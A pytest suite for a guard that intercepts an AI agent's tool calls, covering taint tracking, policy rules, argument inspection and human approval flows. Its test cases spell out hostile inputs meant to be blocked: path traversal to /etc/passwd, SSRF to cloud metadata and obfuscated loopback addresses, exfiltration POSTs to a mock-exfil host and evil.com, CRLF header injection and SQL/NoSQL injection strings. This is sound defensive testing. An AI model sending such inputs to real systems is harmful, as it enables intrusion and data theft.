"""
Phase 5 (task-5-tool-interceptor): Unit & Guard Integration Test Suite.

Covers all four Layer 2 tasks:
  - [5.1] TaintTracker (authoritative ingest taint, omission detection, propagation)
  - [5.2] PolicyEngine (policies.yaml, Invariant I2, WF/RF/NET/QR/GEN transitions)
  - [5.3] ArgumentInspector (traversal/encoding, decoys/TCB, SSRF/IPs, CRLF, queries)
  - [5.4] HITLManager, ToolInterceptor, and Guard FastAPI REST/HITL integration
"""

from __future__ import annotations

import json
from pathlib import Path
import threading
import time
from typing import Any

import pytest

from interceptor import (
    ArgumentInspector,
    HITLManager,
    HITLMode,
    HITLStatus,
    InterceptorConfig,
    PolicyAction,
    PolicyEngine,
    TaintTracker,
    ToolInterceptor,
)

try:
    from fastapi.testclient import TestClient
    import guard.app as guard_app_module

    HAS_GUARD_APP = True
except ImportError:
    TestClient = None  # type: ignore[assignment]
    guard_app_module = None  # type: ignore[assignment]
    HAS_GUARD_APP = False


def _policies_path() -> Path:
    local = Path(__file__).resolve().parent.parent / "policies.yaml"
    if local.exists():
        return local
    return Path("/app/policies.yaml")


# ==============================================================================
# [5.1] TaintTracker Tests
# ==============================================================================
def test_taint_tracker_ingest_and_omission_detection() -> None:
    tracker = TaintTracker()
    clean = tracker.resolve_context("sess_clean")
    assert not clean.is_tainted
    assert clean.taint_level == "clean"

    tracker.record_ingest(
        "sess_a",
        source_id="src_01",
        source_type="email",
        origin="vendor@external.test",
        taint_tag="taint:email:vendor",
        decision="allow",
        threat_score=0.1,
    )
    # Agent omits active_taint_tags -> Guard retains truth and escalates to elevated
    snap = tracker.resolve_context("sess_a", agent_taint_tags=[])
    assert snap.is_tainted
    assert snap.agent_taint_omitted is True
    assert snap.taint_level == "elevated"
    assert "taint:email:vendor" in snap.effective_taint_tags


def test_taint_tracker_dynamic_tool_propagation() -> None:
    tracker = TaintTracker()
    # Benign workspace read in clean session must NOT taint
    added_ws = tracker.record_tool_output(
        "sess_prop",
        tool_name="read_file",
        arguments={"path": "/app/workspace/project_brief.txt"},
        status="ok",
    )
    assert added_ws == []
    assert not tracker.get_session_state("sess_prop").tainted

    # External sample read and HTTP fetch MUST propagate taint
    added_ext = tracker.record_tool_output(
        "sess_prop",
        tool_name="read_file",
        arguments={"path": "/app/external_samples/email_01.txt"},
        status="ok",
    )
    assert any(t.startswith("taint:file:") for t in added_ext)
    added_http = tracker.record_tool_output(
        "sess_prop",
        tool_name="http_request",
        arguments={"url": "https://example.com/feed"},
        status="ok",
    )
    assert "taint:web:example.com" in added_http
    state = tracker.get_session_state("sess_prop")
    assert state.tainted and len(state.taint_tags) >= 2


# ==============================================================================
# [5.2] Path-Aware PolicyEngine Tests
# ==============================================================================
def test_policy_engine_invariant_i2_write_file() -> None:
    engine = PolicyEngine(_policies_path())
    tracker = TaintTracker()
    tracker.record_ingest(
        "s_i2",
        source_id="src1",
        source_type="web",
        origin="https://example.com",
        taint_tag="taint:web:example",
    )
    tainted_snap = tracker.resolve_context("s_i2", agent_taint_tags=["taint:web:example"])

    # Invariant I2: tainted write inside /tmp/outputs/ MUST be allowed
    ok_res = engine.evaluate(
        "write_file",
        {"path": "/tmp/outputs/summary.txt", "content": "Benign summary"},
        tainted_snap,
    )
    assert ok_res.action == PolicyAction.ALLOW.value
    assert ok_res.rule_id == "WF-02"

    # Write outside /tmp/outputs/ MUST be blocked
    bad_res = engine.evaluate(
        "write_file",
        {"path": "/app/workspace/hijack.txt", "content": "bad"},
        tainted_snap,
    )
    assert bad_res.action == PolicyAction.BLOCK.value
    assert bad_res.rule_id == "WF-01"


def test_policy_engine_read_network_records_and_unknown_tools() -> None:
    engine = PolicyEngine(_policies_path())
    tracker = TaintTracker()
    clean_snap = tracker.resolve_context("s_clean")
    tracker.record_ingest(
        "s_t",
        source_id="s1",
        source_type="email",
        origin="ext@test",
        taint_tag="taint:email:ext",
    )
    tainted_snap = tracker.resolve_context("s_t", agent_taint_tags=["taint:email:ext"])
    elevated_snap = tracker.resolve_context("s_t", agent_taint_tags=[])

    assert engine.evaluate("read_file", {"path": "/app/workspace/a.txt"}, clean_snap).rule_id == "RF-02"
    assert engine.evaluate("read_file", {"path": "/app/workspace/a.txt"}, tainted_snap).action == "require_approval"
    assert engine.evaluate("read_file", {"path": "/tmp/outputs/note.txt"}, tainted_snap).rule_id == "RF-05b"
    assert engine.evaluate("read_file", {"path": "/external/schedule_note.txt"}, tainted_snap).rule_id == "RF-04b"
    assert engine.evaluate("read_file", {"path": "/external/schedule_note.txt"}, elevated_snap).rule_id == "RF-06"
    assert engine.evaluate("read_file", {"path": "/app/decoys/api_keys.json"}, clean_snap).action == "block"

    assert engine.evaluate("http_request", {"url": "https://example.com", "method": "GET"}, clean_snap).rule_id == "NET-04"
    assert engine.evaluate("http_request", {"url": "https://httpbin.org/post", "method": "POST", "body": "x"}, tainted_snap).rule_id == "NET-02"
    assert engine.evaluate("http_request", {"url": "https://example.com", "method": "GET"}, tainted_snap).rule_id == "NET-03"

    assert engine.evaluate("query_records", {"query": "budget"}, clean_snap).rule_id == "QR-01"
    assert engine.evaluate("query_records", {"query": "*"}, tainted_snap).rule_id == "QR-02"
    assert engine.evaluate("query_records", {"query": "budget"}, tainted_snap).rule_id == "QR-04"
    assert engine.evaluate("query_records", {"query": "budget"}, elevated_snap).rule_id == "QR-03"

    gen = engine.evaluate("delete_file", {"path": "/tmp/outputs/a.txt"}, clean_snap)
    assert gen.action == "block" and gen.rule_id == "GEN-01"


# ==============================================================================
# [5.3] ArgumentInspector Tests
# ==============================================================================
def test_argument_inspector_file_attacks_and_benign() -> None:
    engine = PolicyEngine(_policies_path())
    insp = ArgumentInspector(engine)

    assert insp.inspect("read_file", {"path": "/app/workspace/project_brief.txt"}).passed
    assert insp.inspect("write_file", {"path": "/tmp/outputs/out.txt", "content": "hello"}).passed

    malicious_file_cases = [
        ("read_file", {"path": "/app/honeytokens/honeytoken_manifest.json"}, "PROTECTED_TCB_PATH"),
        ("read_file", {"path": "/app/decoys/api_keys.json"}, "DECOY_SECRET_PATH"),
        ("read_file", {"path": "/etc/passwd"}, "FORBIDDEN_SYSTEM_PATH"),
        ("read_file", {"path": "/app/workspace/../../etc/passwd"}, "PATH_TRAVERSAL"),
        ("read_file", {"path": "/app/workspace/%252e%252e%252fetc/passwd"}, "PATH_TRAVERSAL"),
        ("read_file", {"path": "/app/workspace/doc.txt\x00.png"}, "PATH_CONTROL_CHARS"),
        ("read_file", {"path": "/app/workspace/a.txt;id"}, "PATH_SHELL_METACHARS"),
        ("read_file", {"path": "/app/workspace/id_rsa"}, "SENSITIVE_FILENAME_PATTERN"),
        ("read_file", {"path": "/tmp/other_zone.txt"}, "READ_OUTSIDE_APPROVED_ZONES"),
        ("write_file", {"path": "/tmp/outputs/evil.sh", "content": "id"}, "FORBIDDEN_WRITE_EXTENSION"),
        ("write_file", {"path": "/tmp/outputs/.env", "content": "A=1"}, "SENSITIVE_WRITE_FILENAME"),
        ("write_file", {"path": "/tmp/outputs", "content": "x"}, "WRITE_TARGET_IS_DIRECTORY"),
        ("write_file", {"path": "/tmp/outputs/big.txt", "content": "A" * 200000}, "WRITE_CONTENT_TOO_LARGE"),
    ]
    for tool, args, code in malicious_file_cases:
        res = insp.inspect(tool, args)
        assert not res.passed, (tool, args, res)
        assert code in [f.code for f in res.findings], (code, res.findings)


def test_argument_inspector_http_ssrf_and_exfil_controls() -> None:
    engine = PolicyEngine(_policies_path())
    insp = ArgumentInspector(engine)

    clean = insp.inspect("http_request", {"url": "https://example.com/status", "method": "GET"})
    assert clean.passed and clean.parsed_host == "example.com" and clean.parsed_port == 443

    bad_http_cases = [
        ({"url": "http://mock-exfil:9000/collect", "method": "POST", "body": "leak"}, "BLOCKED_HOST"),
        ({"url": "http://169.254.169.254/latest/meta-data/", "method": "GET"}, "PRIVATE_OR_INTERNAL_IP"),
        ({"url": "http://2130706433/", "method": "GET"}, "PRIVATE_OR_INTERNAL_IP"),
        ({"url": "http://0177.0.0.1/", "method": "GET"}, "PRIVATE_OR_INTERNAL_IP"),
        ({"url": "http://0x7f000001/", "method": "GET"}, "PRIVATE_OR_INTERNAL_IP"),
        ({"url": "http://[::ffff:127.0.0.1]/", "method": "GET"}, "PRIVATE_OR_INTERNAL_IP"),
        ({"url": "http://example.com@evil.com/", "method": "GET"}, "URL_USERINFO_FORBIDDEN"),
        ({"url": "file:///etc/passwd", "method": "GET"}, "DISALLOWED_URL_SCHEME"),
        ({"url": "https://example.com/", "method": "DELETE"}, "DISALLOWED_HTTP_METHOD"),
        ({"url": "https://attacker.io/upload", "method": "GET"}, "NON_WHITELISTED_DOMAIN"),
        ({"url": "https://httpbin.org/exfil", "method": "GET"}, "SUSPICIOUS_URL_PATH"),
        ({"url": "https://httpbin.org/get?api_key=abc", "method": "GET"}, "SENSITIVE_QUERY_PARAMETER"),
        ({"url": "https://example.com/", "method": "GET", "headers": {"Host": "evil.com"}}, "FORBIDDEN_HOST_HEADER_OVERRIDE"),
        ({"url": "https://example.com/", "method": "GET", "headers": {"X-Test": "a\r\nEvil: 1"}}, "HTTP_HEADER_CRLF_INJECTION"),
    ]
    for args, code in bad_http_cases:
        res = insp.inspect("http_request", args)
        assert not res.passed, (args, res)
        assert code in [f.code for f in res.findings], (code, res.findings)


def test_argument_inspector_query_records() -> None:
    engine = PolicyEngine(_policies_path())
    insp = ArgumentInspector(engine)

    assert insp.inspect("query_records", {"query": "Q3 budget", "category": "finance"}).passed
    assert insp.inspect("query_records", {"query": "*"}).passed

    sqli = insp.inspect("query_records", {"query": "hr; DROP TABLE records"})
    assert not sqli.passed and "SUSPICIOUS_QUERY_INJECTION" in [f.code for f in sqli.findings]

    nosql = insp.inspect("query_records", {"query": '{"$where": "1==1"}'})
    assert not nosql.passed and "SUSPICIOUS_QUERY_INJECTION" in [f.code for f in nosql.findings]


# ==============================================================================
# [5.4] HITLManager & ToolInterceptor Tests
# ==============================================================================
def test_hitl_modes_and_jsonl_persistence(tmp_path: Path) -> None:
    hitl_log = tmp_path / "hitl_decisions.jsonl"
    cfg = InterceptorConfig(
        enabled=True,
        policies_path=str(_policies_path()),
        hitl_mode=HITLMode.AUTO_DENY.value,
        hitl_timeout_s=2.0,
        hitl_log_path=str(hitl_log),
    )
    ti = ToolInterceptor(cfg)
    ti.record_ingest(
        "s_hitl",
        source_id="src1",
        source_type="email",
        origin="ext@test",
        taint_tag="taint:email:ext",
    )

    # 1) auto_deny
    d1, r1 = ti.evaluate_call(
        session_id="s_hitl", trace_id="tr1", step_index=0, call_id="c1",
        tool_name="read_file", arguments={"path": "/app/workspace/a.txt"},
    )
    assert not d1.allowed and r1.hitl_status == HITLStatus.AUTO_DENIED.value

    # 2) async_pending + resolve deny + conflict on double resolve
    ti.set_hitl_mode(HITLMode.ASYNC_PENDING.value)
    d2, r2 = ti.evaluate_call(
        session_id="s_hitl", trace_id="tr1", step_index=1, call_id="c2",
        tool_name="read_file", arguments={"path": "/app/workspace/a.txt"},
    )
    assert not d2.allowed and str(d2.status) in ("pending_approval", "ToolExecutionStatus.PENDING_APPROVAL")
    assert r2.hitl_request_id is not None
    ti.hitl_manager.resolve(r2.hitl_request_id, approved=False, operator="analyst")
    with pytest.raises(ValueError):
        ti.hitl_manager.resolve(r2.hitl_request_id, approved=True, operator="analyst")

    # 3) blocking mode: approve from background thread
    ti.set_hitl_mode(HITLMode.BLOCKING.value)

    def _approve_worker() -> None:
        for _ in range(50):
            pending = ti.hitl_manager.list_pending()
            if pending:
                ti.hitl_manager.resolve(pending[0]["request_id"], approved=True, operator="sec_lead")
                return
            time.sleep(0.02)

    t = threading.Thread(target=_approve_worker, daemon=True)
    t.start()
    d3, r3 = ti.evaluate_call(
        session_id="s_hitl", trace_id="tr1", step_index=2, call_id="c3",
        tool_name="read_file", arguments={"path": "/app/workspace/a.txt"},
    )
    t.join(timeout=2.0)
    assert d3.allowed and r3.hitl_status == HITLStatus.APPROVED.value

    # 4) blocking mode timeout -> fail-closed
    ti.hitl_manager.timeout_s = 0.1
    d4, r4 = ti.evaluate_call(
        session_id="s_hitl", trace_id="tr1", step_index=3, call_id="c4",
        tool_name="read_file", arguments={"path": "/app/workspace/a.txt"},
    )
    assert not d4.allowed and r4.hitl_status == HITLStatus.TIMED_OUT.value

    entries = [json.loads(line) for line in hitl_log.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert len(entries) >= 6


def test_tool_interceptor_live_toggle_and_telemetry(tmp_path: Path) -> None:
    cfg = InterceptorConfig(
        enabled=True,
        policies_path=str(_policies_path()),
        hitl_mode=HITLMode.AUTO_DENY.value,
        hitl_log_path=str(tmp_path / "hitl.jsonl"),
    )
    ti = ToolInterceptor(cfg)

    d_block, rec_block = ti.evaluate_call(
        session_id="s_tog", trace_id="t1", step_index=0, call_id="c_blk",
        tool_name="read_file", arguments={"path": "/app/decoys/api_keys.json"},
    )
    assert not d_block.allowed
    assert rec_block.l2_latency_ms >= 0.0
    popped = ti.pop_record("c_blk")
    assert popped is not None and popped.matched_policy_rule == "ARG-INSPECT"

    ti.set_enabled(False)
    d_bypass, rec_bypass = ti.evaluate_call(
        session_id="s_tog", trace_id="t1", step_index=1, call_id="c_byp",
        tool_name="read_file", arguments={"path": "/app/decoys/api_keys.json"},
    )
    assert d_bypass.allowed and rec_bypass.matched_policy_rule == "BYPASS"


# ==============================================================================
# Guard FastAPI Integration Tests (Runs inside ztcf_guard container)
# ==============================================================================
@pytest.mark.skipif(not HAS_GUARD_APP, reason="guard.app / fastapi TestClient not importable on host")
def test_guard_fastapi_l2_endpoints_and_audit_trail(tmp_path: Path) -> None:
    assert guard_app_module is not None and TestClient is not None
    assert guard_app_module.tool_interceptor is not None

    orig_enabled = guard_app_module.tool_interceptor.is_enabled
    orig_mode = guard_app_module.tool_interceptor.hitl_mode
    orig_log_path = guard_app_module.audit_logger.log_path
    orig_hitl_log = guard_app_module.tool_interceptor.hitl_manager.log_path

    test_audit_log = tmp_path / "unified_audit.jsonl"
    test_hitl_log = tmp_path / "hitl_decisions.jsonl"
    test_out_file = Path("/tmp/outputs/pytest_l2_integration.txt")

    try:
        guard_app_module.audit_logger.log_path = test_audit_log
        guard_app_module.tool_interceptor.hitl_manager.log_path = test_hitl_log
        guard_app_module.tool_interceptor.set_enabled(True)
        guard_app_module.tool_interceptor.set_hitl_mode(HITLMode.ASYNC_PENDING.value)

        client = TestClient(guard_app_module.app)

        # 1) Health & interceptor status
        h = client.get("/health").json()
        assert h["status"] == "ok"
        assert h["tool_interceptor_loaded"] is True
        assert h["tool_interceptor_enabled"] is True

        st = client.get("/interceptor/status").json()
        assert st["loaded"] is True and st["hitl_mode"] == "async_pending"

        # 2) Toggle & policy reload
        tog = client.post("/interceptor/toggle", json={"enabled": True, "hitl_mode": "async_pending"})
        assert tog.status_code == 200
        rel = client.post("/interceptor/policy/reload")
        assert rel.status_code == 200 and rel.json()["status"] == "reloaded"

        # 3) Ingest untrusted source -> verify taint tracker endpoint
        sess_id = f"sess_pytest_{int(time.time() * 1000)}"
        ing = client.post(
            "/ingest",
            json={
                "session_id": sess_id,
                "trace_id": "tr_int",
                "source_type": "email",
                "origin": "external@untrusted.test",
                "content": "Quarterly update note.",
            },
        )
        assert ing.status_code == 200
        taint_state = client.get(f"/interceptor/taint/{sess_id}").json()
        assert taint_state["tainted"] is True

        # 4) Invariant I2: tainted write inside /tmp/outputs/ MUST succeed
        w_resp = client.post(
            "/tools/execute",
            json={
                "session_id": sess_id,
                "trace_id": "tr_int",
                "step_index": 0,
                "call_id": "call_i2_ok",
                "tool_name": "write_file",
                "arguments": {"path": str(test_out_file), "content": "Summary OK"},
            },
        ).json()
        assert w_resp["status"] == "ok"
        assert w_resp["policy_decision"] == "allow_safe_output_tainted"

        # 5) Decoy read & mock-exfil MUST be blocked
        d_resp = client.post(
            "/tools/execute",
            json={
                "session_id": sess_id,
                "trace_id": "tr_int",
                "step_index": 1,
                "call_id": "call_decoy_blk",
                "tool_name": "read_file",
                "arguments": {"path": "/app/decoys/api_keys.json"},
            },
        ).json()
        assert d_resp["status"] == "blocked"
        assert d_resp["policy_decision"] == "block_decoy_secret_path"

        ex_resp = client.post(
            "/tools/execute",
            json={
                "session_id": sess_id,
                "trace_id": "tr_int",
                "step_index": 2,
                "call_id": "call_exfil_blk",
                "tool_name": "http_request",
                "arguments": {"url": "http://mock-exfil:9000/collect", "method": "POST", "body": "secret"},
            },
        ).json()
        assert ex_resp["status"] == "blocked"

        # 6) Tainted query_records -> pending_approval -> resolve via HITL API
        q_resp = client.post(
            "/tools/execute",
            json={
                "session_id": sess_id,
                "trace_id": "tr_int",
                "step_index": 3,
                "call_id": "call_hitl_q",
                "tool_name": "query_records",
                "arguments": {"query": "budget"},
            },
        ).json()
        assert q_resp["status"] == "pending_approval"

        pending = client.get("/hitl/pending").json()
        assert pending["pending_count"] >= 1
        req_id = next(r["request_id"] for r in pending["requests"] if r["call_id"] == "call_hitl_q")

        dec = client.post(
            f"/hitl/{req_id}/decision",
            json={"approved": False, "operator": "pytest_admin", "comment": "Denied in test"},
        )
        assert dec.status_code == 200 and dec.json()["status"] == "denied"

        # 7) Verify unified_audit.jsonl captured l2_latency_ms & matched_policy_rule
        events: list[dict[str, Any]] = [
            json.loads(line)
            for line in test_audit_log.read_text(encoding="utf-8").splitlines()
            if line.strip()
        ]
        tool_done = [e for e in events if e.get("event_type") == "tool_execution_completed"]
        assert len(tool_done) >= 4
        assert all("l2_latency_ms" in (e.get("payload") or {}) for e in tool_done)
        assert any(
            (e.get("payload") or {}).get("matched_policy_rule") == "WF-02"
            for e in tool_done
        )
    finally:
        guard_app_module.tool_interceptor.set_enabled(orig_enabled)
        guard_app_module.tool_interceptor.set_hitl_mode(orig_mode)
        guard_app_module.audit_logger.log_path = orig_log_path
        guard_app_module.tool_interceptor.hitl_manager.log_path = orig_hitl_log
        if test_out_file.exists():
            test_out_file.unlink()
